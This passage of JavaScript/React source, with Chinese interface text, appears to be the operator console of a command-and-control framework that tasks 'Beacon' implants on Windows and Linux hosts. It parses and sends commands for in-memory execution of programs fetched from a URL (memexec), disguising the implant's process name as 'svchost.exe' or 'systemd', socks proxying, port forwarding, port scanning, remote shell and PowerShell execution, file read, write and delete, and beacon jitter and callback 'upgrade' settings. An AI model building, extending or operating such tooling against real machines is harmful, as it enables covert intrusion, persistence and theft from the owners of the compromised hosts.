  if (cmd === 'memexec' || cmd === 'lmemexec' || cmd === 'wmemexec') {
    const positional = []
    for (let i = 0; i < rest.length; i += 1) {
      const token = rest[i]
      if (token === '--url' || token === '--download-url') args.url = rest[++i] || ''
      else if (token === '--path' || token === '--local-path' || token === '--server-path') args.path = rest[++i] || ''
      else if (token === '--mode') args.mode = String(rest[++i] || '').toLowerCase()
      else if (token === '--timeout') args.timeout = Number(rest[++i] || 60)
      else if (token === '--max-bytes') args.max_bytes = Number(rest[++i] || 0)
      else if (token === '--argv' || token === '--args') args.argv = rest[++i] || ''
      else if (token === '--compression' || token === '--encoding') args.compression = rest[++i] || ''
      else if (!token.startsWith('--')) positional.push(token)
    }
    if (args.url === undefined && args.path === undefined && positional[0] !== undefined) {
      if (/^https?:\/\//i.test(positional[0])) args.url = positional[0]
      else args.path = positional[0]
    }
    return { cmd, args }
  }
  if (cmd === 'killtask' || cmd === 'lkilltask' || cmd === 'wkilltask') {
    args.task_id = rest[0] || ''
    return { cmd, args }
  }
  if (cmd === 'download' || cmd === 'ldownload' || cmd === 'wdownload') {
    args.path = rest[0] || ''
    return { cmd, args }
  }
  if (cmd === 'upload' || cmd === 'lupload' || cmd === 'wupload') {
    args.artifact_id = rest[0] || ''
    args.path = rest[1] || ''
    return { cmd, args }
  }
  const pathAliases = {
    lcd: 'cd', lls: 'ls', lcat: 'cat', lpwd: 'pwd', lmkdir: 'mkdir', lrm: 'rm',
    ltail: 'tail', ltee: 'tee', ldd: 'dd', ldf: 'df', lfree: 'free', luname: 'uname',
    lsysinfo: 'sysinfo', lps: 'ps', lnetstat: 'netstat', lwhoami: 'whoami', lenv: 'env',
    wcd: 'cd', wls: 'ls', wcat: 'cat', wpwd: 'pwd', wmkdir: 'mkdir', wrm: 'rm',
    wtail: 'tail', wtee: 'tee', wdd: 'dd', wdf: 'df', wfree: 'free', wuname: 'uname',
    wsysinfo: 'sysinfo', wps: 'ps', wnetstat: 'netstat', wwhoami: 'whoami', wenv: 'env',
  }
  const noPathCommands = new Set(['pwd', 'uname', 'free', 'sysinfo', 'ps', 'netstat', 'whoami', 'env', 'users'])
  const pathCommand = pathAliases[cmd] || cmd
  if (['cd', 'ls', 'cat', 'pwd', 'mkdir', 'rm', 'tail', 'tee', 'dd', 'df', 'uname', 'free', 'sysinfo', 'ps', 'netstat', 'whoami', 'env', 'users'].includes(pathCommand)) {
    if (noPathCommands.has(pathCommand)) return { cmd, args }
    const flags = rest.filter(token => token.startsWith('-'))
    let positional = rest.filter(token => !token.startsWith('-'))
    if (pathCommand === 'dd') {
      args.op = positional[0] || 'read'
      args.path = positional[1] || defaultPath
      if (positional[2] !== undefined) args.offset = Number(positional[2])
      if (positional[3] !== undefined) args.length = Number(positional[3])
    } else if (pathCommand === 'tail') {
      const nIndex = rest.indexOf('-n')
      const nValue = nIndex >= 0 ? rest[nIndex + 1] : rest.find(token => /^-\d+$/.test(token))?.slice(1)
      let lines = Number(nValue || 0)
      if (!lines && positional.length > 1 && /^\d+$/.test(positional[positional.length - 1])) {
        lines = Number(positional.pop())
      }
      args.lines = lines || 20
      args.path = positional[0] || defaultPath
    } else if (pathCommand === 'rm') {
      // Never invent a default target for destructive rm; the plugin also
      // rejects blank paths, cwd, root, and home.
      args.path = positional[0] || ''
    } else if (pathCommand === 'df') {
      args.path = positional[0] || '/'
    } else {
      args.path = positional[0] || defaultPath
    }
    if (pathCommand === 'rm') args.recursive = flags.includes('-r') || flags.includes('-R') || flags.includes('--recursive')
    return { cmd, args }
  }
  if (['mv', 'cp', 'lmv', 'lcp', 'wmv', 'wcp'].includes(cmd)) {
    args.source = rest[0] || ''
    args.target = rest[1] || ''
    return { cmd, args }
  }
  if (['find', 'lfind', 'wfind'].includes(cmd)) {
    args.path = rest[0] || defaultPath
    args.pattern = rest[1] || '*'
    return { cmd, args }
  }
  if (['grep', 'lgrep', 'wgrep'].includes(cmd)) {
    const positional = rest.filter(token => !token.startsWith('-'))
    args.pattern = positional[0] || ''
    args.path = positional[1] || defaultPath
    args.ignore_case = rest.includes('-i')
    return { cmd, args }
  }
  if (cmd === 'kill' || cmd === 'lkill' || cmd === 'wkill') { args.pid = Number(rest[0] || 0); return { cmd, args } }
  if (cmd === 'ping' || cmd === 'lping' || cmd === 'wping') { args.host = rest[0] || ''; if (rest[1]) args.ports = rest[1].split(',').map(Number); return { cmd, args } }
  if (cmd === 'nmap' || cmd === 'lnmap' || cmd === 'wnmap') { args.host = rest[0] || ''; args.ports = rest[1] || ''; args.timeout = Number(rest[2] || 0.5); if (rest[3] !== undefined) args.workers = Number(rest[3]); return { cmd, args } }
  if (rest.length) args.path = rest[0]
  return { cmd, args }
}

function autoTasksFromText(text) {
  return String(text || '').split('\n').map(line => line.trim()).filter(Boolean).map(line => {
    const parsed = commandArgs(line, '.')
    return { command: line, plugin: parsed.cmd, args: parsed.args }
  })
}

const COMMAND_HELP = {
  'cd': { args: 'path', placeholder: '/tmp' },
  'lls': { args: 'path', placeholder: '/tmp' },
  'lcat': { args: 'path', placeholder: '/etc/hosts' },
  'mkdir': { args: 'path', placeholder: '/tmp/newdir' },
  'rm': { args: 'path', placeholder: '/tmp/file' },
  'tail': { args: 'path lines', placeholder: '/var/log/syslog 50' },
  'ping': { args: 'host [ports]', placeholder: '10.0.0.1 80,443,22' },
  'nmap': { args: 'host [ports] [timeout] [workers]', placeholder: '192.168.1.0,192.168.1.1 1-65535' },
  'exec': { args: 'command', placeholder: 'whoami 或 curl http://example.com' },
  'powershell': { args: 'command', placeholder: 'Get-ChildItem C:\\Windows' },
  'socksd': { args: 'port [--listen-host 地址] [--username 用户 --password 密码] | list | stop <server_id>', placeholder: '1080' },
  'luname': { args: '', placeholder: '' },
  'lps': { args: '', placeholder: '' },
  'lnetstat': { args: '', placeholder: '' },
  'netif': { args: '', placeholder: '' },
  'lnetif': { args: '', placeholder: '' },
  'wnetif': { args: '', placeholder: '' },
  'ipconfig': { args: '', placeholder: '' },
  'ifconfig': { args: '', placeholder: '' },
  'wps': { args: '', placeholder: '' },
  'wnetstat': { args: '', placeholder: '' },
  'tasks': { args: '', placeholder: '' },
  'killtask': { args: 'task_id', placeholder: 'task_xxxxxxxxx' },
  'settings': { args: '--min --max --current --jitter --finish --concurrency', placeholder: '--max 30 --min 5' },
  'upgrade': { args: '--url|--host --port --protocol [--token] [--key]', placeholder: '--host 10.0.0.5 --port 9001 --protocol tcp' },
  'fork': { args: '', placeholder: '' },
  'killbeacon': { args: '', placeholder: '' },
  'processhide': { args: 'new_name', placeholder: 'systemd / svchost.exe' },
  'portfwd': { args: 'listen_port target | stop <id> | list', placeholder: '8888 10.0.0.5:80 或 http://example.com:8080' },
  'memexec': { args: 'path|url [--timeout 60] [--mode path|url]', placeholder: 'C:/temp/program.exe 或 http://server/program.exe' },
  'curl': { args: '[选项] URL', placeholder: 'curl -o /tmp/out.txt https://example.com 或 curl -T /tmp/a.txt https://example.com/upload/' },
}

function blobToBase64(blob) {
  return new Promise((resolve, reject) => {
    const reader = new FileReader()
    reader.onload = () => {
      const result = String(reader.result || '')
      resolve(result.includes(',') ? result.split(',', 2)[1] : result)
    }
    reader.onerror = () => reject(reader.error || new Error('读取本地文件失败'))
    reader.readAsDataURL(blob)
  })
}

function normalizeTaskData(task) {
  return task?.result?.data || task?.data || {}
}

function formatTaskOutput(task) {
  const data = normalizeTaskData(task)
  if (Array.isArray(data.entries)) {
    const lines = [`${data.path || ''}  (${data.entries.length} entries)`]
    for (const entry of data.entries) {
      const type = entry.kind === 'dir' ? 'd' : entry.kind === 'error' ? '?' : '-'
      const mode = String(entry.mode || '----------')
      const modeText = mode.length >= 10 ? type + mode.slice(1) : type + '---------'
      const owner = entry.owner ?? entry.uid ?? '—'
      const group = entry.group ?? entry.gid ?? '—'
      lines.push(`${modeText} ${owner}:${group} ${String(entry.size ?? 0).padStart(10)} ${entry.mtime || ''} ${entry.name}`)
    }
    if (data.truncated) lines.push('[result truncated by plugin/source limit]')
    return lines.join('\n')
  }
  if (typeof data.text === 'string' && data.text) {
    return data.text + (data.truncated ? '\n[file content truncated by transport limit]' : '')
  }
  return task.output || task.error || JSON.stringify(task.result || {})
}


function formatPluginHelp(data, platform = '') {
  if (!data) return '未获取到帮助信息'
  if (!data.found) return data.error || '未找到对应的插件帮助'
  if (data.list) {
    const items = data.items || []
    const builtins = data.builtins || []
    const lines = [
      `插件中文帮助 · ${String(platform || data.platform || '全部').toUpperCase()} · 共 ${items.length} 项`,
      '帮助内容保存在服务端，仅本地展示，不会下发到 Beacon。',
      '',
      '输入 help <插件名或命令> 查看详细说明，例如：help lls / help ls / help portfwd / help onboard_cpu',
      '',
      '--- 插件列表 ---',
    ]
    for (const item of items) {
      const cmd = (item.commands || []).join(', ') || item.name
      lines.push(`${cmd}  —  ${item.display_name || item.name}`)
      if (item.summary) lines.push(`  ${item.summary}`)
    }
    if (builtins.length) {
      lines.push('', '--- 终端内置命令 ---')
      for (const item of builtins) {
        lines.push(`${(item.commands || [item.name]).join(', ')}  —  ${item.summary || item.display_name}`)
      }
    }
    return lines.join('\n')
  }
  if (!data.item) {
    const matches = data.matches || []
    const lines = [`“${data.query || ''}”匹配到多个插件，请使用更精确的名称：`, '']
    for (const item of matches) {
      const cmd = (item.commands || []).join(', ') || item.name
      lines.push(`${cmd}  ${item.display_name || item.name}  [${item.kind}/${item.name}]`)
      if (item.summary) lines.push(`  ${item.summary}`)
    }
    lines.push('', '例如：help lls、help wls、help portfwd、help onboard_cpu')
    return lines.join('\n')
  }
  const item = data.item
  const commands = (item.commands || []).join(', ') || item.name
  const aliases = (item.aliases || []).filter(alias => alias !== item.name && !(item.commands || []).includes(alias))
  const lines = [
    `【${item.display_name || item.name}】`,
    `插件：${item.kind}/${item.name}`,
    `命令：${commands}${aliases.length ? `（终端可简写：${aliases.join(', ')}）` : ''}`,
    `平台：${item.platform || 'all'} · 风险：${item.risk || '—'}`,
    '帮助来源：服务端本地帮助目录（不会下发到 Beacon）',
    '',
    '功能说明：',
    item.summary || '—',
    '',
    '用法：',
    item.usage || '—',
  ]
  if (item.args?.length) {
    lines.push('', '参数：')
    for (const arg of item.args) {
      lines.push(`  ${arg.name}${arg.required ? '（必填）' : '（可选）'}：${arg.description}`)
    }
  }
  if (item.examples?.length) {
    lines.push('', '示例：')
    for (const example of item.examples) lines.push(`  ${example}`)
  }
  if (item.notes) lines.push('', `注意：${item.notes}`)
  const otherMatches = (data.matches || []).filter(match => !(match.kind === item.kind && match.name === item.name))
  if (otherMatches.length) {
    lines.push('', '其他相近匹配：')
    for (const match of otherMatches.slice(0, 6)) {
      const cmd = (match.commands || []).join(', ') || match.name
      lines.push(`  ${cmd}  ${match.display_name || match.name}  [${match.kind}/${match.name}]`)
    }
  }
  return lines.join('\n')
}

function formatTransferBytes(value) {
  const n = Math.max(0, Number(value || 0))
  if (n >= 1024 ** 3) return `${(n / 1024 ** 3).toFixed(2)} GB`
  if (n >= 1024 ** 2) return `${(n / 1024 ** 2).toFixed(2)} MB`
  if (n >= 1024) return `${(n / 1024).toFixed(1)} KB`
  return `${n} B`
}

function transferChannelToken(item) {
  const match = String(item?.path || '').match(/^\/(?:u|d)\/([A-Za-z0-9_-]{8,})/)
  if (!match) return '—'
  const token = match[1]
  return `${token.slice(0, 6)}…${token.slice(-4)}`
}

function isDocumentVisible() {
  return typeof document === 'undefined' || !document.hidden
}

async function waitTask(taskId, onUpdate, options = {}) {
  let current = null
  let lastStatus = ''
  const timeoutMs = options.timeoutMs === undefined ? 300000 : Number(options.timeoutMs || 0)
  let deadline = timeoutMs > 0 ? Date.now() + timeoutMs : 0
  const shouldPoll = typeof options.shouldPoll === 'function' ? options.shouldPoll : null
  const isCancelled = typeof options.isCancelled === 'function' ? options.isCancelled : null
  while (!deadline || Date.now() < deadline) {
    await new Promise(r => setTimeout(r, 1000))
    if (isCancelled?.()) return { ...(current || {}), cancelledClient: true }
    // Pause task.show polling while the browser tab or owning page pane is
    // hidden.  The task keeps running on the Beacon; polling resumes as soon
    // as the user returns to the page.
    if (!isDocumentVisible() || (shouldPoll && !shouldPoll())) {
      if (deadline) deadline += 1000
      continue
    }
    current = await action('task.show', { task_id: taskId })
    if (current.status !== lastStatus) {
      lastStatus = current.status
      onUpdate?.(current)
    }
    if (['succeeded', 'failed', 'cancelled'].includes(current.status)) return current
  }
  return { ...(current || {}), timedOut: true }
}

async function runTaskAndWait(beaconId, plugin, args = {}, onUpdate) {
  const task = await action('task.create', { beacon_id: beaconId, plugin, args })
  onUpdate?.({ ...task, phase: 'created' })
  return waitTask(task.id, onUpdate)
}

const ActivePaneContext = React.createContext(true)

function usePaneActive() {
  return React.useContext(ActivePaneContext)
}

function useActivePolling(callback, intervalMs, active = true) {
  useEffect(() => {
    if (!active) return undefined
    const run = () => { if (isDocumentVisible()) void callback?.() }
    run()
    const id = setInterval(run, intervalMs)
    const onVisibility = () => { if (isDocumentVisible()) run() }
    document.addEventListener('visibilitychange', onVisibility)
    return () => {
      clearInterval(id)
      document.removeEventListener('visibilitychange', onVisibility)
    }
  }, [active, intervalMs, callback])
}

const KeepAlivePane = React.memo(function KeepAlivePane({ active, children, baseClass = 'persistent-page', className = '' }) {
  const activeRef = useRef(active)
  const scrollPositionsRef = useRef(new Map())
  activeRef.current = active
  useLayoutEffect(() => {
    if (!active) return undefined
    const restore = () => {
      scrollPositionsRef.current.forEach((position, element) => {
        if (!element || !element.isConnected) return
        if (typeof element.scrollTop === 'number' && Math.abs(element.scrollTop - position.top) > 0.5) element.scrollTop = position.top
        if (typeof element.scrollLeft === 'number' && Math.abs(element.scrollLeft - position.left) > 0.5) element.scrollLeft = position.left
      })
    }
    let frame = null
    let timer = null
    if (typeof window !== 'undefined' && typeof window.requestAnimationFrame === 'function') {
      frame = window.requestAnimationFrame(restore)
      timer = window.setTimeout(restore, 60)
    } else {
      restore()
    }
    return () => {
      if (frame !== null && typeof window !== 'undefined') window.cancelAnimationFrame(frame)
      if (timer !== null && typeof window !== 'undefined') window.clearTimeout(timer)
    }
  }, [active])
  const rememberScroll = (event) => {
    if (!activeRef.current) return
    const target = event.target
    if (!target || target.nodeType !== 1 || typeof target.scrollTop !== 'number') return
    scrollPositionsRef.current.set(target, { top: target.scrollTop, left: target.scrollLeft })
  }
  return <ActivePaneContext.Provider value={Boolean(active)}><div className={`${baseClass} ${active ? 'active' : ''} ${className}`.trim()} onScrollCapture={rememberScroll}>{children}</div></ActivePaneContext.Provider>
})

function LineFilter({ entries, filter, setFilter, nextFilter, setNextFilter }) {
  const [pattern, setPattern] = useState('')
  const [mode, setMode] = useState('off')
  const [error, setError] = useState('')
  const apply = () => {
    setError('')
    if (!pattern.trim()) {
      setFilter({ pattern: '', mode: 'off', ids: [] })
      setNextFilter('')
      return
    }
    try { new RegExp(pattern, 'i') } catch (err) { setError(`正则无效：${err.message}`); return }
    if (mode === 'next') {
      setNextFilter(pattern)
      setFilter({ pattern: '', mode: 'off', ids: [] })
    } else if (mode === 'current') {
      setFilter({ pattern, mode: 'current', ids: entries.map(item => item.id) })
      setNextFilter('')
    } else if (mode === 'sticky') {
      setFilter({ pattern, mode: 'sticky', ids: [] })
      setNextFilter('')
    } else {
      setFilter({ pattern: '', mode: 'off', ids: [] })
      setNextFilter('')
    }
  }
  const clear = () => {
    setPattern(''); setMode('off'); setError('')
    setFilter({ pattern: '', mode: 'off', ids: [] }); setNextFilter('')
  }
  return <div className="filter-bar filter-bar-rich">
    <input placeholder="正则，例如 error|timeout|README" value={pattern} onChange={e => setPattern(e.target.value)} onKeyDown={e => e.key === 'Enter' && apply()} />
    <select value={mode} onChange={e => setMode(e.target.value)}>
      <option value="off">关闭筛选</option>
      <option value="current">筛选当前屏幕</option>
      <option value="next">筛选下一条结果</option>
      <option value="sticky">持续筛选</option>
    </select>
    <button className="primary" onClick={apply}>应用</button>
    <button className="ghost" onClick={clear}>清除</button>
    {nextFilter && <span className="micro filter-active">NEXT: {nextFilter}</span>}
    {filter.mode !== 'off' && <span className="micro filter-active">ACTIVE: {filter.mode} / {filter.pattern}</span>}
    {error && <span className="filter-error">{error}</span>}
  </div>
}

function filterText(text, pattern) {
  if (!pattern) return text
  try {
    const re = new RegExp(pattern, 'i')
    return text.split('\n').filter(line => re.test(line)).join('\n')
  } catch { return text }
}

function shellQuote(value) {
  return `'${String(value ?? '').replace(/'/g, "'\\''")}'`
}

function windowsQuote(value) {
  const text = String(value ?? '')
  if (!text) return '""'
  if (!/[\s"&|<>^]/.test(text)) return text
  return '"' + text.replace(/(\\*)"/g, '$1$1\\"').replace(/(\\+)$/, '$1$1') + '"'
}

function quoteQuickValue(value, quote, platform) {
  const text = String(value ?? '')
  if (!text || quote === 'none') return text
  if (quote === 'posix') return shellQuote(text)
  if (quote === 'windows') return windowsQuote(text)
  if (platform === 'windows') return windowsQuote(text)
  return shellQuote(text)
}

function buildQuickTemplateCommand(item, values, platform, cwd) {
  let command = String(item.template || item.command || '')
  for (const param of item.params || []) {
    let value = values[param.key]
    if (param.type === 'checkbox') value = value ? 'true' : ''
    const raw = String(value ?? '').trim()
    const effective = raw === '' && param.default_from === 'cwd' ? String(cwd || '.') : raw
    let replacement = ''
    if (effective !== '' || !param.omit_if_empty) {
      const quoted = quoteQuickValue(effective, param.quote || 'auto', platform)
      replacement = `${param.prefix || ''}${quoted}${param.suffix || ''}`
    }
    command = command.split(`{${param.name}}`).join(replacement)
  }
  return command.replace(/\s+/g, ' ').trim()
}

function BeaconConsole({ beacon, plugins, listeners, onBack }) {
  const paneActive = usePaneActive()
  const paneActiveRef = useRef(paneActive)
  const mountedRef = useRef(true)
  paneActiveRef.current = paneActive
  useEffect(() => () => { mountedRef.current = false }, [])
  const [tab, setTab] = useState('terminal')
  const [beaconInfo, setBeaconInfo] = useState(beacon)
  const [beaconSettings, setBeaconSettings] = useState({ fast_interval: 5, slow_interval: 30, finish_delay: 5, jitter: 0.2, max_concurrent_tasks: 8, current_interval: 5 })
  const [settingsDirty, setSettingsDirty] = useState(false)
  const [settingsMsg, setSettingsMsg] = useState('')
  const [beaconNote, setBeaconNote] = useState('')
  const [noteDirty, setNoteDirty] = useState(false)
  const [noteMsg, setNoteMsg] = useState('')
  const [upgradeForm, setUpgradeForm] = useState({ protocol: 'tcp', target: '', port: '', token: '', key: '' })
  const [protocolMsg, setProtocolMsg] = useState('')
  const [path, setPath] = useState('.')
  const [entries, setEntries] = useState([])
  const [fileChildren, setFileChildren] = useState({})
  const [expandedDirs, setExpandedDirs] = useState({})
  const [selectedFile, setSelectedFile] = useState(null)
  const [fileEdit, setFileEdit] = useState('')
  const [fileMode, setFileMode] = useState('view')
  const [fileMsg, setFileMsg] = useState('')
  const [createFileOpen, setCreateFileOpen] = useState(false)
  const [createFileDir, setCreateFileDir] = useState('.')
  const [createFileName, setCreateFileName] = useState('')
  const [createFileContent, setCreateFileContent] = useState('')
  const [createFileBusy, setCreateFileBusy] = useState(false)
  const [deleteFileOpen, setDeleteFileOpen] = useState(false)
  const [deleteTarget, setDeleteTarget] = useState(null)
  const [fileActionEntry, setFileActionEntry] = useState(null)
  const [outputs, setOutputs] = useState([])
  const [taskHistory, setTaskHistory] = useState([])
  const [clearedTaskIds, setClearedTaskIds] = useState(() => new Set())
  const [queueMsg, setQueueMsg] = useState('')
  const [stopBusy, setStopBusy] = useState(false)
  const [input, setInput] = useState('')
  const [history, setHistory] = useState([])
  const [historyEntries, setHistoryEntries] = useState([])
  const [historyIndex, setHistoryIndex] = useState(-1)
  const [showSuggest, setShowSuggest] = useState(false)
  const [filter, setFilter] = useState({ pattern: '', mode: 'off' })
  const [nextFilter, setNextFilter] = useState('')
  const [busy, setBusy] = useState(false)
  const [pySubmitting, setPySubmitting] = useState(false)
  const terminalRef = useRef(null)
  const terminalScrollRef = useRef({ top: 0, follow: true })
  const currentPathRef = useRef(path)
  const selectedFileRef = useRef(null)
  currentPathRef.current = path
  selectedFileRef.current = selectedFile
  const [parallelTaskCount, setParallelTaskCount] = useState(0)
  const initialPythonDraft = useRef(loadPythonDraft(beacon.id))
  const [pyName, setPyName] = useState(initialPythonDraft.current.name)
  const [pyScript, setPyScript] = useState(initialPythonDraft.current.script)
  const [templates, setTemplates] = useState([])
  const [templateName, setTemplateName] = useState('')
  const [templateMsg, setTemplateMsg] = useState('')
  useEffect(() => {
    try {
      localStorage.setItem(PYTHON_DRAFT_PREFIX + beacon.id, JSON.stringify({ name: pyName, script: pyScript, updated_at: Date.now() }))
    } catch { /* ignore unavailable storage or quota errors */ }
  }, [beacon.id, pyName, pyScript])
  const [quickModule, setQuickModule] = useState('system')
  const [quickDialog, setQuickDialog] = useState(null)
  const [quickSearch, setQuickSearch] = useState('')
  const [quickValues, setQuickValues] = useState({})
  const pluginNames = useMemo(() => {
    const prefix = beacon.platform === 'windows' ? 'w' : 'l'
    const base = plugins.filter(p => p.kind === 'implant' && p.platform === beacon.platform).flatMap(p => p.commands?.length ? p.commands : [p.name]).map(name => name.startsWith(prefix) && name.length > 1 ? name.slice(1) : name)
    return [...new Set(['help', 'clear', 'socks start', 'socks stop', 'socks status', ...base])]
  }, [plugins, beacon.platform])
  const suggestions = useMemo(() => {
    const trimmed = input.trim()
    if (/^help\s+/i.test(trimmed)) {
      const query = trimmed.replace(/^help\s+/i, '').toLowerCase()
      return pluginNames.filter(name => name.toLowerCase().includes(query)).slice(0, 10)
    }
    return pluginNames.filter(name => name.toLowerCase().startsWith(trimmed.split(/\s+/)[0].toLowerCase())).slice(0, 10)
  }, [input, pluginNames])

  const localFetch = async (url, options = {}) => {
    const res = await fetch(url, { ...options, headers: { 'X-Client-Key': sessionStorage.getItem('pyexec_token') || '', ...(options.headers || {}) } })
    return res.json()
  }
  const loadHistory = useCallback(async () => {
    const data = await localFetch('/api/local/history?limit=2000')
    const items = data.items || []
    setHistoryEntries(items)
    setHistory(items.map(item => item.command))
  }, [])
  const loadTaskHistory = useCallback(async () => {
    try {
      const tasks = await action('task.list', { beacon_id: beacon.id, limit: 50, compact: true, output_limit: 0 })
      setTaskHistory((tasks || []).reverse())
    } catch { /* transient refresh errors are shown by the main app */ }
  }, [beacon.id])
  useActivePolling(loadTaskHistory, 8000, paneActive)
  const recordHistory = async (command, kind = 'command') => {
    await localFetch('/api/local/history', {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ command, kind, beacon_id: beacon.id, beacon_host: beacon.hostname }),
    })
    await loadHistory()
  }
  const loadTemplates = useCallback(async () => {
    const data = await localFetch('/api/local/templates')
    setTemplates(data.items || [])
  }, [])
  useEffect(() => { loadHistory(); loadTemplates() }, [loadHistory, loadTemplates])

  const noteDirtyRef = useRef(noteDirty)
  const settingsDirtyRef = useRef(settingsDirty)
  noteDirtyRef.current = noteDirty
  settingsDirtyRef.current = settingsDirty
  const loadBeaconInfo = useCallback(async () => {
    try {
      const info = await action('beacon.show', { beacon_id: beacon.id })
      setBeaconInfo(info)
      if (!noteDirtyRef.current) setBeaconNote(info.note || '')
      if (!settingsDirtyRef.current) {
        const s = info.settings || {}
        setBeaconSettings({
          fast_interval: s.fast_interval ?? info.heartbeat_fast ?? 5,
          slow_interval: s.slow_interval ?? info.heartbeat_slow ?? 30,
          finish_delay: s.finish_delay ?? info.result_finish_delay ?? 5,
          jitter: s.jitter ?? info.heartbeat_jitter ?? 0.2,
          max_concurrent_tasks: s.max_concurrent_tasks ?? info.max_concurrent_tasks ?? 8,
          current_interval: info.heartbeat_interval ?? s.current_interval ?? 5,
        })
      }
    } catch (err) { setSettingsMsg(err.message) }
  }, [beacon.id])
  useActivePolling(loadBeaconInfo, 1000, paneActive && tab === 'control')
  const updateBeaconSetting = (key, value) => {
    setSettingsDirty(true)
    setBeaconSettings(prev => ({ ...prev, [key]: value }))
  }
  const saveBeaconSettings = async () => {
    setSettingsMsg('')
    try {
      const out = await action('beacon.settings', { beacon_id: beacon.id, settings: {
        fast_interval: Number(beaconSettings.fast_interval),
        slow_interval: Number(beaconSettings.slow_interval),
        finish_delay: Number(beaconSettings.finish_delay),
        jitter: Number(beaconSettings.jitter),
        max_concurrent_tasks: Number(beaconSettings.max_concurrent_tasks),
        current_interval: Number(beaconSettings.current_interval),
      } })
      setSettingsDirty(false)
      setSettingsMsg(out?.task ? `设置任务已下发：${out.task.id}` : '设置已下发')
      await loadBeaconInfo()
    } catch (err) { setSettingsMsg(err.message) }
  }

  const saveBeaconNote = async () => {
    setNoteMsg('')
    try {
      const saved = await action('beacon.note', { beacon_id: beacon.id, note: beaconNote })
      setNoteDirty(false)
      setNoteMsg(`备注已保存 · ${saved.note_updated_at || ''}`)
      await loadBeaconInfo()
    } catch (err) { setNoteMsg(err.message) }
  }


  const upgradeProtocol = async () => {
    const target = String(upgradeForm.target || '').trim()
    if (!target) { setProtocolMsg('请输入目标 IP 或 URL'); return }
    setProtocolMsg('')
    try {
      const args = { protocol: upgradeForm.protocol }
      if (target.includes('://')) args.url = target
      else args.host = target
      if (String(upgradeForm.port || '').trim()) args.port = Number(upgradeForm.port)
      if (String(upgradeForm.token || '').trim()) args.token = upgradeForm.token.trim()
      if (String(upgradeForm.key || '').trim()) args.key = upgradeForm.key.trim()
      const task = await action('task.create', { beacon_id: beacon.id, plugin: 'upgrade', args })
      setProtocolMsg(`协议升级任务已下发：${task.id} · ${upgradeForm.protocol} · ${target}${args.port ? `:${args.port}` : ''}`)
      await loadBeaconInfo()
    } catch (err) { setProtocolMsg(err.message) }
  }

  const loadDir = useCallback(async (target = path) => {
    setBusy(true); setFileMsg(''); setFileActionEntry(null)
    try {
      const taskRecord = await action('file.list', { beacon_id: beacon.id, path: target })
      setFileMsg(`任务已下发 · ${taskRecord.id} · 等待 Beacon 领取…`)
      const task = await waitConsoleTask(taskRecord.id, state => {
        if (state.status === 'dispatched') setFileMsg(`Beacon 已获取任务 · 正在读取目录…`)
      })
      if (task.timedOut) { setFileMsg(`等待超时 · 当前状态：${task.status || 'unknown'} · 请检查 Beacon 是否在线`)
      } else {
        const data = normalizeTaskData(task)
        if (data.entries) { setEntries(data.entries); setFileChildren({}); setExpandedDirs({}); setPath(data.path || target); setFileMsg(data.truncated ? '目录已读取 · Beacon 已获取任务 · 结果按传输限制截断' : '目录已读取 · Beacon 已获取任务') }
        else setFileMsg(task.output || task.error || '目录读取失败')
      }
    } catch (err) { setFileMsg(err.message) } finally { setBusy(false) }
  }, [beacon.id, path])
  useEffect(() => { if (paneActive && tab === 'files' && !entries.length) loadDir('.') }, [paneActive, tab])

  const loadChildDir = async (target) => {
    try {
      const taskRecord = await action('file.list', { beacon_id: beacon.id, path: target })
      const task = await waitConsoleTask(taskRecord.id, state => {
        if (state.status === 'dispatched') setFileMsg(`Beacon 已获取任务 · 正在展开 ${target}…`)
      })
      if (task.timedOut) throw new Error(`展开目录等待超时：${taskRecord.id}`)
      const data = normalizeTaskData(task)
      if (!data.entries) throw new Error(task.output || task.error || '目录读取失败')
      setFileChildren(prev => ({ ...prev, [target]: data.entries }))
    } catch (err) { setFileMsg(err.message) }
  }

  const toggleDir = async (entry) => {
    const target = entry.path
    if (expandedDirs[target]) {
      setExpandedDirs(prev => { const next = { ...prev }; delete next[target]; return next })
      return
    }
    setExpandedDirs(prev => ({ ...prev, [target]: true }))
    if (!fileChildren[target]) await loadChildDir(target)
  }

  const openFile = async (entry, initialMode = 'view') => {
    if (entry.kind === 'dir') { await toggleDir(entry); return }
    setBusy(true); setFileMsg('')
    try {
      const taskRecord = await action('file.read', { beacon_id: beacon.id, path: entry.path, length: 4 * 1024 * 1024 })
      setFileMsg(`任务已下发 · ${taskRecord.id} · 等待 Beacon 领取…`)
      const task = await waitConsoleTask(taskRecord.id, state => {
        if (state.status === 'dispatched') setFileMsg('Beacon 已获取任务 · 正在读取文件…')
      })
      if (task.timedOut) { setFileMsg(`等待超时 · 当前状态：${task.status || 'unknown'} · 请检查 Beacon 是否在线`)
      } else {
        const data = normalizeTaskData(task)
        const binary = !!data.binary
        setSelectedFile({ path: entry.path, name: entry.name, text: data.text || task.output || '', binary, content_b64: data.content_b64 || '', truncated: !!data.truncated })
        setFileEdit(data.text || '')
        setFileMode(initialMode === 'edit' && !binary ? 'edit' : 'view')
        if (initialMode === 'edit' && binary) setFileMsg('二进制文件无法文本编辑，已切换为查看')
        else setFileMsg(data.truncated ? '文件已读取 · Beacon 已获取任务 · 内容已截断' : '文件已读取 · Beacon 已获取任务')
      }
    } catch (err) { setFileMsg(err.message) } finally { setBusy(false) }
  }
  const saveSelectedFile = async () => {
    if (!selectedFile?.path || selectedFile.binary) return
    setBusy(true); setFileMsg('')
    try {
      const taskRecord = await action('file.write', { beacon_id: beacon.id, path: selectedFile.path, content: fileEdit })
      setFileMsg(`任务已下发 · ${taskRecord.id} · 等待 Beacon 领取…`)
      const task = await waitConsoleTask(taskRecord.id, state => {
        if (state.status === 'dispatched') setFileMsg('Beacon 已获取任务 · 正在写入文件…')
      })
      if (task.timedOut) setFileMsg(`等待超时 · 当前状态：${task.status || 'unknown'} · 请检查 Beacon 是否在线`)
      else {
        setSelectedFile(prev => ({ ...prev, text: fileEdit }))
        setFileMsg(`已保存 ${selectedFile.path} · ${task.output || task.status}`)
        await loadDir(path)
      }
    } catch (err) { setFileMsg(err.message) } finally { setBusy(false) }
  }
  const openCreateFile = () => {
    setCreateFileDir(path || '.')
    setCreateFileName('')
    setCreateFileContent('')
    setCreateFileBusy(false)
    setCreateFileOpen(true)
  }
  const createTargetFile = async () => {
    const name = createFileName.trim()
    if (!name) { setFileMsg('请输入文件名'); return }
    const dir = (createFileDir.trim() || '.').replace(/\/+$/, '')
